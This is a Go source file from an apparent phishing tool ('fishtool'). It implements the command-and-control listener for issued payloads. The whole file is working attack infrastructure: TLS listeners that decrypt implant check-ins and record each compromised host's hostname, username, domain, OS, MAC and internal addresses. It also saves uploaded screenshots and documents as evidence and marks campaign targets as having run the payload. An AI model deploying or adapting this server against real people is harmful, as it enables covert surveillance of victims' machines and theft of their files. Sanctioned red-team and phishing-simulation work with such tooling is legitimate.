package beacon

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"fishtool/internal/api/shared"
	"fishtool/internal/attachmentfile"
	"fishtool/internal/crypto"
	"fishtool/internal/doctime"
	domainagent "fishtool/internal/domain/agent"
	domaintracking "fishtool/internal/domain/tracking"
	"fishtool/internal/dropevent"
	"fishtool/internal/guard"
	"fishtool/internal/logutil"
	eventssvc "fishtool/internal/service/events"
	"fishtool/internal/store"
)

type Store interface {
	GetListener(ctx context.Context, id string) (domainagent.Listener, error)
	SetListenerStatus(ctx context.Context, id, status string) error
	ListRunningListeners(ctx context.Context) ([]domainagent.Listener, error)
	GetIssuedPayload(ctx context.Context, payloadID string) (domainagent.IssuedPayload, error)
	ClaimPayloadSequence(ctx context.Context, payloadID string, session []byte, seq int64) (bool, error)
	GetOrCreateRun(ctx context.Context, run domainagent.PayloadRun) (domainagent.PayloadRun, error)
	UpsertHost(ctx context.Context, h domainagent.Host, link domainagent.HostPayloadLink) (domainagent.Host, domainagent.HostPayloadLink, error)
	GetHost(ctx context.Context, id string) (domainagent.Host, error)
	RebindHost(ctx context.Context, fromHostID, toHostID, payloadID string) error
	SetRunHost(ctx context.Context, runID, hostID string) error
	InsertObservation(ctx context.Context, o domainagent.Observation) (domainagent.Observation, error)
	InsertEvidence(ctx context.Context, e domainagent.Evidence) (domainagent.Evidence, error)
	PruneOldestEvidenceByPayload(ctx context.Context, payloadID, category string, maxFiles, keep int) (removed []string, kept []string, err error)
	GetTarget(ctx context.Context, campaignID, targetID string) (store.CampaignTarget, error)
	WriteCampaignEvent(ctx context.Context, e store.CampaignEvent) error
	WriteDropEvent(ctx context.Context, e store.DropEvent) error
}

type managedListener struct {
	listener net.Listener
	config   domainagent.Listener
	cancel   context.CancelFunc
	server   *http.Server
}

type Service struct {
	store       Store
	mu          sync.RWMutex
	closed      bool
	opMu        sync.Mutex
	opLocks     map[string]*sync.Mutex
	listeners   map[string]*managedListener
	evidenceDir string
	connSlots   chan struct{}
	largeSlots  chan struct{}
	guard       atomic.Pointer[guard.Guard]
	keyring     atomic.Pointer[crypto.BeaconKeyring]
	tlsCert     atomic.Pointer[tls.Certificate]
	broker      *eventssvc.Broker
	drops       *dropevent.Recorder
}

const (
	maxBeaconConnections = 64
	maxLargeFrameSlots   = 8
	maxConnsPerIP        = 32
	largeFrameThreshold  = 1 << 20
	maxEvidenceBytes     = 16 << 20
	evidenceMaxFiles     = 100
	evidenceKeepFiles    = 80
)

func New(st Store, evidenceDir string) *Service {
	return &Service{
		store:       st,
		listeners:   map[string]*managedListener{},
		opLocks:     map[string]*sync.Mutex{},
		evidenceDir: evidenceDir,
		connSlots:   make(chan struct{}, maxBeaconConnections),
		largeSlots:  make(chan struct{}, maxLargeFrameSlots),
		drops:       dropevent.New(st),
	}
}

func (s *Service) SetGuard(g *guard.Guard)                { s.guard.Store(g) }
func (s *Service) SetKeyring(kr *crypto.BeaconKeyring)    { s.keyring.Store(kr) }
func (s *Service) SetTLSCertificate(cert tls.Certificate) { s.tlsCert.Store(&cert) }
func (s *Service) SetBroker(b *eventssvc.Broker)          { s.broker = b }

func (s *Service) publish(typ, campaignID string) {
	if s.broker != nil {
		s.broker.Publish(eventssvc.Event{Topic: eventssvc.TopicBeacon, Type: typ, CampaignID: campaignID})
	}
}

func (s *Service) lockListener(id string) func() {
	s.opMu.Lock()
	mu, ok := s.opLocks[id]
	if !ok {
		mu = &sync.Mutex{}
		s.opLocks[id] = mu
	}
	s.opMu.Unlock()
	mu.Lock()
	return mu.Unlock
}

func (s *Service) StartListener(ctx context.Context, id string) error {
	unlock := s.lockListener(id)
	defer unlock()
	s.mu.RLock()
	closed := s.closed
	_, running := s.listeners[id]
	s.mu.RUnlock()
	if closed {
		return errors.New("beacon service is closed")
	}
	if running {
		return nil
	}
	cfg, err := s.store.GetListener(ctx, id)
	if err != nil {
		return fmt.Errorf("get listener: %w", err)
	}
	addr := net.JoinHostPort(cfg.BindAddr, strconv.Itoa(cfg.Port))
	rawLn, err := net.Listen("tcp", addr)
	if err != nil {
		return fmt.Errorf("listen %s: %w", addr, err)
	}
	cert := s.tlsCert.Load()
	if cert == nil {
		eph, err := crypto.NewEphemeralBeaconTLSCert()
		if err != nil {
			_ = rawLn.Close()
			return fmt.Errorf("generate TLS cert: %w", err)
		}
		cert = &eph
	}
	ln := tls.NewListener(newPerIPListener(rawLn, maxConnsPerIP), &tls.Config{
		Certificates: []tls.Certificate{*cert},
		MinVersion:   tls.VersionTLS12,
	})
	listenCtx, cancel := context.WithCancel(context.Background())
	srv := &http.Server{
		Handler:           s.beaconHTTPHandler(cfg),
		MaxHeaderBytes:    8 << 10,
		ReadHeaderTimeout: 15 * time.Second,
		ReadTimeout:       120 * time.Second,
		WriteTimeout:      30 * time.Second,
		IdleTimeout:       75 * time.Second,
		BaseContext:       func(net.Listener) context.Context { return listenCtx },
	}
	ml := &managedListener{listener: rawLn, config: cfg, cancel: cancel, server: srv}
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		_ = rawLn.Close()
		cancel()
		return errors.New("beacon service is closed")
	}
	if _, ok := s.listeners[id]; ok {
		s.mu.Unlock()
		_ = rawLn.Close()
		cancel()
		return nil
	}
	s.listeners[id] = ml
	s.mu.Unlock()
	if err := s.store.SetListenerStatus(ctx, id, domainagent.ListenerRunning); err != nil {
		_ = rawLn.Close()
		cancel()
		s.mu.Lock()
		if s.listeners[id] == ml {
			delete(s.listeners, id)
		}
		s.mu.Unlock()
		return fmt.Errorf("set listener status: %w", err)
	}
	s.publish(eventssvc.TypeBeaconListener, "")
	go s.serveListener(id, ml, ln)
	return nil
}

func (s *Service) serveListener(id string, ml *managedListener, ln net.Listener) {
	err := ml.server.Serve(ln)
	s.mu.Lock()
	if s.listeners[id] != ml {
		s.mu.Unlock()
		return
	}
	delete(s.listeners, id)
	s.mu.Unlock()
	if err == nil || errors.Is(err, http.ErrServerClosed) {
		return
	}
	logutil.Errorf("beacon listener %s stopped serving: %v", id, err)
	writeCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	_ = s.store.SetListenerStatus(writeCtx, id, domainagent.ListenerStopped)
	s.publish(eventssvc.TypeBeaconListener, "")
}

func (s *Service) StopListener(ctx context.Context, id string) error {
	unlock := s.lockListener(id)
	defer unlock()
	s.mu.Lock()
	ml, ok := s.listeners[id]
	if ok {
		delete(s.listeners, id)
	}
	s.mu.Unlock()
	if ok {
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		if err := ml.server.Shutdown(shutdownCtx); err != nil {
			_ = ml.server.Close()
		}
		ml.cancel()
	}
	err := s.store.SetListenerStatus(ctx, id, domainagent.ListenerStopped)
	if err == nil {
		s.publish(eventssvc.TypeBeaconListener, "")
	}
	return err
}

func (s *Service) IsRunning(id string) bool {
	s.mu.RLock()
	defer s.mu.RUnlock()
	_, ok := s.listeners[id]
	return ok
}

func (s *Service) RunningCount() int {
	if s == nil {
		return 0
	}
	s.mu.RLock()
	defer s.mu.RUnlock()
	return len(s.listeners)
}

func (s *Service) RestoreRunningListeners(ctx context.Context) error {
	listeners, err := s.store.ListRunningListeners(ctx)
	if err != nil {
		return fmt.Errorf("list running listeners: %w", err)
	}
	for _, l := range listeners {
		if err := s.StartListener(ctx, l.ID); err != nil {
			_ = s.store.SetListenerStatus(ctx, l.ID, domainagent.ListenerStopped)
			logutil.Errorf("beacon: restore listener %s (%s:%d) failed, marked stopped: %v", l.ID, l.BindAddr, l.Port, err)
			continue
		}
		logutil.Infof("beacon: restored listener %s (%s:%d)", l.ID, l.BindAddr, l.Port)
	}
	return nil
}

func (s *Service) Close() {
	s.mu.Lock()
	s.closed = true
	listeners := s.listeners
	s.listeners = map[string]*managedListener{}
	s.mu.Unlock()
	shutdownCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	var wg sync.WaitGroup
	for _, ml := range listeners {
		wg.Add(1)
		go func(m *managedListener) {
			defer wg.Done()
			if err := m.server.Shutdown(shutdownCtx); err != nil {
				_ = m.server.Close()
			}
			m.cancel()
		}(ml)
	}
	wg.Wait()
}

func (s *Service) beaconHTTPHandler(cfg domainagent.Listener) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		g := s.guard.Load()
		if g != nil && !g.AllowC2IP(shared.ClientIPKey(r)) {
			w.WriteHeader(http.StatusForbidden)
			return
		}
		select {
		case s.connSlots <- struct{}{}:
			defer func() { <-s.connSlots }()
		default:
			http.Error(w, "busy", http.StatusServiceUnavailable)
			return
		}
		env, err := readEnvelope(w, r)
		if err != nil || env == nil {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		if env.PlainLen > largeFrameThreshold {
			select {
			case s.largeSlots <- struct{}{}:
				defer func() { <-s.largeSlots }()
			default:
				http.Error(w, "busy", http.StatusServiceUnavailable)
				return
			}
		}
		kr := s.keyring.Load()
		if kr == nil {
			w.WriteHeader(http.StatusServiceUnavailable)
			return
		}
		priv := kr.GetPrivate(env.KeyID)
		if priv == nil {
			w.WriteHeader(http.StatusForbidden)
			return
		}
		plain, err := DecryptEnvelope(env, priv)
		if err != nil {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		frame, err := ParseInnerFrame(plain)
		if err != nil {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		sourceIP := remoteHost(r.RemoteAddr)
		if !s.processFrame(context.WithoutCancel(r.Context()), cfg, env.KeyID, frame, sourceIP) {
			w.WriteHeader(http.StatusGone)
			return
		}
		w.WriteHeader(http.StatusNoContent)
	})
}

func readEnvelope(w http.ResponseWriter, r *http.Request) (*Envelope, error) {
	r.Body = http.MaxBytesReader(w, r.Body, 20<<20)
	var head [3]byte
	if _, err := io.ReadFull(r.Body, head[:]); err != nil {
		return nil, err
	}
	if head[0] != OuterMagic || head[1] != OuterVersion {
		return nil, fmt.Errorf("bad magic/version")
	}
	keyLen := int(head[2])
	if keyLen == 0 || keyLen > MaxKeyIDLen {
		return nil, fmt.Errorf("bad key id length")
	}
	keyBuf := make([]byte, keyLen)
	if _, err := io.ReadFull(r.Body, keyBuf); err != nil {
		return nil, err
	}
	var fixed [OuterFixedAfterKeyID]byte
	if _, err := io.ReadFull(r.Body, fixed[:]); err != nil {
		return nil, err
	}
	env := &Envelope{Version: head[1], KeyID: string(keyBuf)}
	off := 0
	copy(env.ConnNonce[:], fixed[off:off+ConnNonceLen])
	off += ConnNonceLen
	copy(env.RSACipher[:], fixed[off:off+RSAKeyWrapLen])
	off += RSAKeyWrapLen
	copy(env.GCMNonce[:], fixed[off:off+GCMNonceLen])
	off += GCMNonceLen
	env.PlainLen = binary.BigEndian.Uint32(fixed[off : off+4])
	if env.PlainLen < InnerHeaderLen || env.PlainLen > MaxFramePlainBytes {
		return nil, fmt.Errorf("frame length out of range")
	}
	body := make([]byte, int(env.PlainLen)+GCMTagLen)
	if _, err := io.ReadFull(r.Body, body); err != nil {
		return nil, err
	}
	env.Ciphertext = body
	return env, nil
}

func (s *Service) processFrame(ctx context.Context, cfg domainagent.Listener, frameKeyID string, frame *InnerFrame, sourceIP string) bool {
	if !ValidPayloadID(frame.PayloadID) {
		return false
	}
	issued, err := s.store.GetIssuedPayload(ctx, frame.PayloadID)
	if err != nil {
		return false
	}
	if issued.Status != domainagent.PayloadActive {
		return false
	}
	if issued.KeyID != "" && issued.KeyID != frameKeyID {
		return false
	}
	if issued.ExpiresAt.Valid() && doctime.Now().After(issued.ExpiresAt) {
		return false
	}
	g := s.guard.Load()
	if g != nil && !g.AllowC2Payload(frame.PayloadID) {
		return false
	}
	if s.targetEmailBlocked(ctx, issued) {
		return false
	}
	fresh, err := s.store.ClaimPayloadSequence(ctx, frame.PayloadID, frame.Session[:], int64(frame.Seq))
	if err != nil || !fresh {
		return false
	}
	sessionHex := hex.EncodeToString(frame.Session[:])
	run, err := s.store.GetOrCreateRun(ctx, domainagent.PayloadRun{
		PayloadID: frame.PayloadID, ListenerID: cfg.ID, SessionID: sessionHex,
		SourceIP: sourceIP, ClientVersion: "v2",
	})
	if err != nil {
		logutil.Warnf("beacon: get/create run: %v", err)
		return false
	}
	switch frame.MsgType {
	case MsgTypeEvents:
		s.processEvents(ctx, issued, run, frame.Body, sourceIP)
	case MsgTypeArtifact:
		s.processArtifact(ctx, issued, run, frame.Body, sourceIP)
	}
	return true
}

func (s *Service) targetEmailBlocked(ctx context.Context, issued domainagent.IssuedPayload) bool {
	g := s.guard.Load()
	if g == nil || issued.CampaignID == "" || issued.TargetID == "" {
		return false
	}
	blocked, _ := s.drops.EmailBlocked(ctx, g.EmailBlocked, issued.CampaignID, issued.TargetID, "c2", "邮箱在黑名单中，回连未入库")
	return blocked
}

func (s *Service) processEvents(ctx context.Context, issued domainagent.IssuedPayload, run domainagent.PayloadRun, body []byte, sourceIP string) {
	var prof domainagent.AgentProfileConfig
	if err := json.Unmarshal([]byte(issued.AgentSnapshotJSON), &prof); err != nil {
		logutil.Warnf("beacon: decode agent snapshot: %v", err)
		return
	}
	decoded, err := domainagent.DecodeWireBody(prof.Wire, prof.Wire.ContentType, body)
	if err != nil {
		logutil.Warnf("beacon: decode wire body: %v", err)
		return
	}
	instType := map[string]string{}
	for _, mi := range prof.Modules {
		instType[mi.ID] = mi.Type
	}
	now := doctime.Now()
	var hostInfo hostCanon
	var observations []domainagent.Observation
	mapped := map[string]map[string]any{}
	for k, v := range decoded.Fields {
		idx := strings.IndexByte(k, '.')
		if idx <= 0 {
			continue
		}
		inst, field := k[:idx], k[idx+1:]
		if _, ok := mapped[inst]; !ok {
			mapped[inst] = map[string]any{}
		}
		mapped[inst][field] = v
	}
	// Emit $records first and merge any $field(...) values for the same instance
	// into the record so a default layout using both $field and $records does
	// not insert duplicate observations for the same module.
	recordSeen := map[string]bool{}
	for _, rec := range decoded.Records {
		inst := rec.Module
		mt := instType[inst]
		if mt == "" {
			mt = rec.Type
		}
		mergedFields := make(map[string]any, len(rec.Fields))
		for k, v := range rec.Fields {
			mergedFields[k] = v
		}
		if extra, ok := mapped[inst]; ok && !recordSeen[inst] {
			for k, v := range extra {
				if _, exists := mergedFields[k]; !exists {
					mergedFields[k] = v
				}
			}
		}
		recordSeen[inst] = true
		observations = append(observations, domainagent.Observation{
			RunID: run.ID, PayloadID: issued.PayloadID, Instance: inst, ModuleType: mt,
			SchemaVersion: 1, DataJSON: mustJSON(mergedFields), CapturedAt: now,
		})
		projectCanonical(mt, mergedFields, &hostInfo)
	}
	mappedInsts := make([]string, 0, len(mapped))
	for inst := range mapped {
		if !recordSeen[inst] {
			mappedInsts = append(mappedInsts, inst)
		}
	}
	sort.Strings(mappedInsts)
	for _, inst := range mappedInsts {
		data := mapped[inst]
		observations = append(observations, domainagent.Observation{
			RunID: run.ID, PayloadID: issued.PayloadID, Instance: inst, ModuleType: instType[inst],
			SchemaVersion: 1, DataJSON: mustJSON(data), CapturedAt: now,
		})
		projectCanonical(instType[inst], data, &hostInfo)
	}
	if len(observations) == 0 && len(decoded.Artifacts) == 0 {
		return
	}
	hostInfo.PublicIP = sourceIP
	// Compute fingerprint BEFORE filling the display fallback "Unknown", so
	// hosts without hostname/MAC still isolate by payload_id ("unknown|<pid>").
	fingerprint := hostFingerprint(hostInfo, issued.PayloadID)
	if hostInfo.Hostname == "" && hostInfo.InternalIPs == "" && hostInfo.MACs == "" {
		hostInfo.Hostname = "Unknown"
	}
	host, _, err := s.store.UpsertHost(ctx, domainagent.Host{
		Fingerprint: fingerprint, Hostname: hostInfo.Hostname, Username: hostInfo.Username,
		Domain: hostInfo.Domain, OSVersion: hostInfo.OSVersion, MACAddresses: hostInfo.MACs,
		InternalIPs: hostInfo.InternalIPs, PublicIP: sourceIP,
	}, domainagent.HostPayloadLink{
		PayloadID: issued.PayloadID, CampaignID: issued.CampaignID, TargetID: issued.TargetID,
		TargetLabel: issued.TargetLabel,
	})
	if err != nil {
		logutil.Warnf("beacon: upsert host: %v", err)
		return
	}
	firstHostBind := run.HostID == ""
	if run.HostID != "" && run.HostID != host.ID {
		if oldHost, gerr := s.store.GetHost(ctx, run.HostID); gerr == nil && oldHost.Fingerprint == hostFingerprint(hostCanon{}, issued.PayloadID) {
			if rerr := s.store.RebindHost(ctx, oldHost.ID, host.ID, issued.PayloadID); rerr == nil {
				run.HostID = host.ID
				firstHostBind = true
			}
		}
	}
	if err := s.store.SetRunHost(ctx, run.ID, host.ID); err != nil {
		logutil.Warnf("beacon: bind run host: %v", err)
		return
	}
	for _, o := range observations {
		o.HostID = host.ID
		if _, err := s.store.InsertObservation(ctx, o); err != nil {
			logutil.Warnf("beacon: insert observation: %v", err)
		}
	}
	for _, a := range decoded.Artifacts {
		s.storeEvidence(ctx, issued.PayloadID, run.ID, host.ID, a.Category, a.Name, a.Data)
	}
	if firstHostBind {
		s.publish(eventssvc.TypeBeaconCheckin, issued.CampaignID)
		if issued.CampaignID != "" && issued.TargetID != "" {
			meta, _ := json.Marshal(map[string]string{
				"payload_id": issued.PayloadID, "host_id": host.ID,
				"hostname": host.Hostname, "username": host.Username, "os_version": host.OSVersion,
			})
			_ = s.store.WriteCampaignEvent(ctx, store.CampaignEvent{
				CampaignID: issued.CampaignID, TargetID: issued.TargetID,
				EventType: string(domaintracking.EventPayloadExecuted), IP: sourceIP, MetadataJSON: string(meta),
			})
		}
	}
}

func (s *Service) processArtifact(ctx context.Context, issued domainagent.IssuedPayload, run domainagent.PayloadRun, body []byte, sourceIP string) {
	art, err := ParseArtifactBody(body)
	if err != nil {
		return
	}
	if len(art.Data) > maxEvidenceBytes {
		return
	}
	hostID := run.HostID
	if hostID == "" {
		fingerprint := hostFingerprint(hostCanon{}, issued.PayloadID)
		host, _, herr := s.store.UpsertHost(ctx, domainagent.Host{
			Fingerprint: fingerprint, Hostname: "Unknown", PublicIP: sourceIP,
		}, domainagent.HostPayloadLink{
			PayloadID: issued.PayloadID, CampaignID: issued.CampaignID, TargetID: issued.TargetID, TargetLabel: issued.TargetLabel,
		})
		if herr == nil {
			hostID = host.ID
			_ = s.store.SetRunHost(ctx, run.ID, hostID)
		}
	}
	s.storeEvidence(ctx, issued.PayloadID, run.ID, hostID, art.Category, art.Name, art.Data)
}

func (s *Service) storeEvidence(ctx context.Context, payloadID, runID, hostID, category, name string, data []byte) {
	if strings.TrimSpace(s.evidenceDir) == "" {
		return
	}
	cat := strings.TrimSpace(category)
	switch cat {
	case "screenshots", "截图", "evidence", "letters":
	default:
		cat = "evidence"
	}
	safeName, err := attachmentfile.SafeStorageName(name)
	if err != nil || safeName == "" {
		return
	}
	safeName = strings.ReplaceAll(safeName, "\\", "_")
	safeName = filepath.Base(safeName)
	ext := strings.ToLower(filepath.Ext(safeName))
	if !allowedEvidenceExtensions[ext] {
		return
	}
	storageName := safeName
	dir := filepath.Join(s.evidenceDir, cat, payloadID)
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return
	}
	path := filepath.Join(dir, storageName)
	if _, err := os.Stat(path); err == nil {
		storageName = strings.TrimSuffix(safeName, ext) + "_" + hex.EncodeToString(randomBytes(4)) + ext
		path = filepath.Join(dir, storageName)
	}
	f, err := os.OpenFile(path, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		return
	}
	_, werr := f.Write(data)
	cerr := f.Close()
	if werr != nil || cerr != nil {
		_ = os.Remove(path)
		return
	}
	sum := sha256.Sum256(data)
	_, _ = s.store.InsertEvidence(ctx, domainagent.Evidence{
		PayloadID: payloadID, RunID: runID, HostID: hostID, Category: cat,
		Name: safeName, StorageName: storageName, ContentType: contentTypeForExt(ext),
		SizeBytes: int64(len(data)), SHA256: hex.EncodeToString(sum[:]),
	})
	s.pruneEvidence(cat, payloadID)
}

func (s *Service) pruneEvidence(category, payloadID string) {
	dir := filepath.Join(s.evidenceDir, category, payloadID)
	removed, kept, err := s.store.PruneOldestEvidenceByPayload(context.Background(), payloadID, category, evidenceMaxFiles, evidenceKeepFiles)
	if err == nil {
		for _, name := range removed {
			_ = os.Remove(filepath.Join(dir, name))
		}
	}
	entries, rerr := os.ReadDir(dir)
	if rerr != nil || len(entries) <= evidenceMaxFiles {
		return
	}
	protected := make(map[string]bool, len(kept))
	for _, n := range kept {
		protected[n] = true
	}
	type ev struct {
		name string
		mod  time.Time
	}
	var files []ev
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		if info, err := e.Info(); err == nil {
			files = append(files, ev{e.Name(), info.ModTime()})
		}
	}
	sort.Slice(files, func(i, j int) bool { return files[i].mod.Before(files[j].mod) })
	for i := 0; i < len(files) && len(files)-i > evidenceKeepFiles; i++ {
		if protected[files[i].name] || time.Since(files[i].mod) < 10*time.Minute {
			continue
		}
		_ = os.Remove(filepath.Join(dir, files[i].name))
	}
}

func mustJSON(v any) string {
	b, err := json.Marshal(v)
	if err != nil {
		return "{}"
	}
	return string(b)
}

type hostCanon struct {
	Hostname, Username, Domain, OSVersion, MACs, InternalIPs, PublicIP string
}

func projectCanonical(moduleType string, data map[string]any, h *hostCanon) {
	str := func(key string) string {
		v, ok := data[key]
		if !ok || v == nil {
			return ""
		}
		switch x := v.(type) {
		case string:
			return x
		default:
			b, _ := json.Marshal(x)
			return string(b)
		}
	}
	switch moduleType {
	case "system.identity":
		if v := str("hostname"); v != "" && h.Hostname == "" {
			h.Hostname = v
		}
		if v := str("username"); v != "" && h.Username == "" {
			h.Username = v
		}
		if v := str("domain"); v != "" && h.Domain == "" {
			h.Domain = v
		}
	case "system.os":
		if v := str("os_version"); v != "" && h.OSVersion == "" {
			h.OSVersion = v
		}
	case "system.network":
		if v := str("mac_addresses"); v != "" && h.MACs == "" {
			h.MACs = v
		}
		if v := str("internal_ips"); v != "" && h.InternalIPs == "" {
			h.InternalIPs = v
		}
	}
}

func hostFingerprint(h hostCanon, fallback string) string {
	host := strings.ToLower(strings.TrimSpace(h.Hostname))
	macs := normalizeMACList(h.MACs)
	if host == "" && macs == "" {
		return "unknown|" + fallback
	}
	return host + "|" + macs
}

func normalizeMACList(raw string) string {
	parts := strings.FieldsFunc(raw, func(r rune) bool { return r == ',' || r == ';' || r == ' ' })
	seen := map[string]bool{}
	var out []string
	for _, p := range parts {
		p = strings.ToUpper(strings.TrimSpace(p))
		if p == "" || p == "00:00:00:00:00:00" || seen[p] {
			continue
		}
		seen[p] = true
		out = append(out, p)
	}
	sort.Strings(out)
	return strings.Join(out, ",")
}

var allowedEvidenceExtensions = map[string]bool{
	".jpg": true, ".jpeg": true, ".png": true, ".gif": true, ".bmp": true, ".webp": true,
	".pdf": true, ".txt": true, ".csv": true, ".log": true,
	".doc": true, ".docx": true, ".xls": true, ".xlsx": true, ".ppt": true, ".pptx": true,
	".zip": true, ".7z": true, ".gz": true, ".mp4": true,
}

func contentTypeForExt(ext string) string {
	switch ext {
	case ".jpg", ".jpeg":
		return "image/jpeg"
	case ".png":
		return "image/png"
	case ".gif":
		return "image/gif"
	case ".bmp":
		return "image/bmp"
	case ".webp":
		return "image/webp"
	case ".pdf":
		return "application/pdf"
	case ".txt", ".csv", ".log":
		return "text/plain; charset=utf-8"
	}
	if ct := mime.TypeByExtension(ext); ct != "" {
		return ct
	}
	return "application/octet-stream"
}

func randomBytes(n int) []byte {
	b := make([]byte, n)
	_, _ = io.ReadFull(rand.Reader, b)
	return b
}

func ValidPayloadID(id string) bool { return validPayloadID(id) }

func validPayloadID(id string) bool {
	if len(id) != 32 {
		return false
	}
	allZero := true
	for _, r := range id {
		if !((r >= '0' && r <= '9') || (r >= 'a' && r <= 'f') || (r >= 'A' && r <= 'F')) {
			return false
		}
		if r != '0' {
			allZero = false
		}
	}
	return !allZero
}

func remoteHost(addr string) string {
	if host, _, err := net.SplitHostPort(addr); err == nil {
		return host
	}
	return addr
}

type perIPListener struct {
	net.Listener
	mu     sync.Mutex
	counts map[string]int
	cap    int
}

func newPerIPListener(ln net.Listener, cap int) *perIPListener {
	return &perIPListener{Listener: ln, counts: map[string]int{}, cap: cap}
}

func (l *perIPListener) Accept() (net.Conn, error) {
	for {
		conn, err := l.Listener.Accept()
		if err != nil {
			return nil, err
		}
		ip := remoteHost(conn.RemoteAddr().String())
		l.mu.Lock()
		if l.counts[ip] >= l.cap {
			l.mu.Unlock()
			_ = conn.Close()
			continue
		}
		l.counts[ip]++
		l.mu.Unlock()
		return &countingConn{Conn: conn, listener: l, ip: ip}, nil
	}
}

func (l *perIPListener) release(ip string) {
	l.mu.Lock()
	l.counts[ip]--
	if l.counts[ip] <= 0 {
		delete(l.counts, ip)
	}
	l.mu.Unlock()
}

type countingConn struct {
	net.Conn
	once     sync.Once
	listener *perIPListener
	ip       string
}

func (c *countingConn) Close() error {
	c.once.Do(func() { c.listener.release(c.ip) })
	return c.Conn.Close()
}
